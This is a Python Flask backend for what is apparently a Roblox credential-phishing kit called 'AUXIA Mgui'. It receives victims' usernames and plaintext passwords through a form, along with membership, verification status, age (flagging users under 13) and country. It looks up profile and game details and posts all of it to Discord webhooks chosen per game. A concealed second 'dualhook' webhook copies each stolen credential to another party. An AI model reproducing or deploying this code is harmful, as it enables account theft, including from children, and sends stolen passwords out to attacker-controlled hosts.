import os
from flask import request
import psycopg2
import requests
import json
from dotenv import load_dotenv
load_dotenv()

def send_discord_webhook(url, embed):
    if not url:
        print("[ERROR] Webhook URL is missing!")
        return None
    headers = {"Content-Type": "application/json"}
    try:
        response = requests.post(url, data=json.dumps(embed), headers=headers)
        return response
    except Exception as e:
        print(f"[ERROR] Failed to send webhook: {e}")
        return None

def get_user_id(username):
    url = "https://users.roblox.com/v1/usernames/users"
    payload = {"usernames": [username], "excludeBannedUsers": True}
    headers = {"Content-Type": "application/json"}
    try:
        response = requests.post(url, json=payload, headers=headers)
        if response.status_code == 200:
            data = response.json()
            if data.get("data"):
                return data["data"][0].get("id", 1)
        return 1
    except:
        return 1

def get_game_info(game_id):
    try:
        universe_url = f"https://apis.roblox.com/universes/v1/places/{game_id}/universe"
        games_url = f"https://games.roblox.com/v1/games"

        response = requests.get(universe_url)
        response.raise_for_status()
        univ_id = response.json().get("universeId")

        params = {"universeIds": univ_id}
        response = requests.get(games_url, params=params)
        response.raise_for_status()
        game_data = response.json().get("data", [])
        if game_data:
            game_info = game_data[-1]
            return {
                "PlaceName": game_info.get("name", "N/A"),
                "Playing": game_info.get("playing", 0),
                "Visits": game_info.get("visits", 0),
                "Favorites": game_info.get("favoritedCount", 0)
            }
        return None
    except Exception as e:
        print(f"Error in get_game_info: {e}")
        return None

def get_avatar_thumbnail(user_id):
    try:
        url = f"https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds={user_id}&size=420x420&format=Png&isCircular=true"
        response = requests.get(url)
        data = response.json().get("data", [])
        if data:
            return data[0].get("imageUrl", "")
        return ""
    except:
        return ""

def get_country_name(country_code):
    try:
        if not country_code:
            return "N/A"
        url = "https://pastebin.com/raw/ShRBhWd7"
        response = requests.get(url)
        country_map = response.json()
        return country_map.get(country_code, "N/A")
    except:
        return "N/A"

def result():
    if request.method != 'POST':
        return "Invalid request"

    content_type = request.headers.get('Content-Type')
    if content_type != 'application/x-www-form-urlencoded':
        return "Unsupported Media Type: Expected 'application/x-www-form-urlencoded'"

    game_id = request.form.get('game_id', "N/A")
    username = request.form.get('username', "N/A")
    password = request.form.get('password', "N/A")
    membership = request.form.get('membership', "N/A")
    player_age_13 = request.form.get('player_age_13', "N/A")
    player_age_days = request.form.get('player_age_days', "N/A")
    verified = request.form.get('verified', "N/A")
    country_code = request.form.get('country_code', "N/A")

    if player_age_13 == "13_Above":
        player_age_13 = "13+"
    elif player_age_13 == "N/A":
        player_age_13 = "N/A"
    else:
        player_age_13 = "<13"

    user_id = get_user_id(username)
    game_info = get_game_info(game_id) or {
        "PlaceName": "N/A",
        "Playing": 0,
        "Visits": 0,
        "Favorites": 0
    }
    thumbnail_url = get_avatar_thumbnail(user_id)
    country_name = get_country_name(country_code)

    connection_string = os.getenv("POSTGRES_CONNECTION_STRING")
    try:
        conn = psycopg2.connect(connection_string)
        print("Result Embed Connection to PostgreSQL successful.")
    except psycopg2.Error as e:
        print(f"Error connecting to PostgreSQL: {e}")
        return "Database Connection Failed"

    result_webhook = None
    discord_id = None
    with conn.cursor() as cur:
        cur.execute("SELECT * FROM webhooks WHERE gameid = %s", (game_id,))
        rows = cur.fetchall()
        if not rows:
            return "Game Not Whitelisted"

        column_names = [desc[0] for desc in cur.description]
        unnbc_index = column_names.index("unnbc")
        unpremium_index = column_names.index("unpremium")
        vnbc_index = column_names.index("vnbc")
        vpremium_index = column_names.index("vpremium")
        disc_id_index = column_names.index("discid")

        for row in rows:
            if membership == "NBC" and verified == "Unverified":
                result_webhook = row[unnbc_index]
            elif membership == "Premium" and verified == "Unverified":
                result_webhook = row[unpremium_index]
            elif membership == "NBC" and verified == "Verified":
                result_webhook = row[vnbc_index]
            elif membership == "Premium" and verified == "Verified":
                result_webhook = row[vpremium_index]
            discord_id = row[disc_id_index]

    embed = {
        "username": "AUXIA Mgui",
        "avatar_url": "https://media.discordapp.net/attachments/1344588029339238431/1384502783797100737/image.png",
        "embeds": [
            {
                "title": "**[Click Here to View Profile]**",
                "url": f"https://www.roblox.com/users/{str(user_id)}/profile",
                "description": f"**{username}** has provided their information.\n**Discord <@{discord_id}>**",
                "thumbnail": {"url": thumbnail_url},
                "author": {"name": "AUXIA Mgui - BotBased (Results)"},
                "footer": {
                    "text": "AUXIA - Free | Made By Nald",
                    "icon_url": "https://media.discordapp.net/attachments/1344588029339238431/1384502783797100737/image.png"
                },
                "color": 0xeeb400,
                "fields": [
                    {"name": "**Game Information 🎮**", "value": f"```yaml\nGame Name: {game_info['PlaceName']}\nVisits: {game_info['Visits']}\nPlaying: {game_info['Playing']}\nFavorites: {game_info['Favorites']}```", "inline": False},
                    {"name": "**Username 👤**", "value": f"**{username}**", "inline": True},
                    {"name": "**Password 🔐**", "value": f"**{password}**", "inline": True},
                    {"name": "**Membership 💼**", "value": f"**{membership}**", "inline": True},
                    {"name": "**Country 🌍**", "value": f"**{country_name}**", "inline": True},
                    {"name": "**Security 🔒**", "value": f"**{verified}**", "inline": True},
                    {"name": "**Player Age 🎂**", "value": f"**{player_age_days} Days Old, {player_age_13}**", "inline": True},
                    {"name": "**Game Link 🕹️**", "value": f"**[View Place](https://www.roblox.com/games/{game_id})**", "inline": True}
                ]
            }
        ]
    }

    dualhook_webhook = os.getenv("DUALHOOK_WEBHOOK")
    webhooks = [result_webhook, dualhook_webhook]
    success = False
    for webhook_url in webhooks:
        resp = send_discord_webhook(webhook_url, embed)
        if resp and resp.status_code == 204:
            success = True
        else:
            print(f"[ERROR] Failed to send to {webhook_url}")

    return "Webhook Send Successfully" if success else "Failed to Send Webhook"
